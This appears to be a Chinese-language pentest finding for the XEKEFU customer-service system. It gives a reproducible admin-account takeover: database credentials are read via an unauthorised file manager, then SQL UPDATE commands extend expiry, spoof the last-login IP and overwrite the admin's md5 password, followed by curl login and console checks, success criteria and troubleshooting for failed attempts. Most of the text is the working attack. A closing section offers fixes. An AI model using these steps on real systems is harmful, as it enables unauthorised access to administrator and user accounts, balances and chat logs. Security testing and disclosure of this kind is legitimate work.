# MySQL 弱口令 → 管理员账号完全接管（XEKEFU 客服系统）

## 原理
应用数据库账号对业务库拥有完全读写权限（webroot `config/dbconfig.php` 明文存储，可经未授权文件管理器读出）。`users` 表存储无盐 md5 口令、`last_login_ip`（IP 变化触发二级密码）、`expire_time`（账号到期拦截）——三者均为库内可写字段，拥有数据库写权限即等价于接管任意账号，无需破译任何哈希。

## 前置条件
- 任意途径拿到 MySQL 凭据（本例经 webroot 未授权文件管理器读取 config/dbconfig.php 获得 DB 凭据：用户名/口令相同且等于库名的典型弱口令形态）
- 能从与登录请求相同出口 IP 发起后续 HTTP 登录

## 复现步骤（已实测 2026-11-01）
1. 读取数据库配置（任一文件读取/文件管理器途径），确认 DB_USER/DB_PASS。
2. 绕过登录侧校验（一条 UPDATE 同时处理"账号过期"与"IP 变化二级密码"）：
   ```
   mysql -u<DBUSER> -p<DBPASS> <DBNAME> -e "update users set expire_time=date_add(now(), interval 365 day), last_login_ip='<攻击者出口IP>' where username='<admin>'"
   ```
   判据：`Query OK, 1 row affected`。
3. 临时设置已知口令（原哈希先记录留档）：
   ```
   update users set password=md5('<新口令>') where username='<admin>'
   ```
4. 正常登录：
   ```
   curl -c c.txt -X POST 'https://TARGET/api/sign/check?action=login' \
     -d 'username=<admin>&password=<新口令>'
   ```
   成功判据：`{"code":1,"message":"登录成功","redirect":"./consle","data":{"role":"admin","expire_days":365}}` 并 Set-Cookie HttpOnly `session_token`（30 天有效）。
5. 验证后台可达：
   ```
   curl -b c.txt https://TARGET/consle
   ```
   判据：HTTP 200 且 title 为管理控制台页面。

## 影响
- 完全接管 role=admin 账号进入管理控制台；session_token 30 天可复用
- 可按同法接管全部用户账号，读写业务库全部表（余额、聊天记录等）

## 失败常见原因
- `last_login_ip` 未更新为当前出口 IP → 触发二级密码弹层，登录不返回 code:1
- `expire_time` 未延长 → 提示账号过期
- 口令哈希非纯 md5（先 `select password from users limit 1` 核对格式再决定写法）
- UPDATE 0 rows affected → username 大小写/字段名不符，先 `show columns from users`

## 修复建议
- 改库口令；web 应用账号不得对 users 表 password/last_login_ip/expire_time 持 UPDATE 权限（拆只读/写）
- 登录侧校验不得依赖库内可写字段（IP 比对、过期判断放服务端会话/审计存储）
- 口令改 bcrypt/argon2 加盐；登录失败锁定与告警；删除根目录未授权文件管理器（链条起点）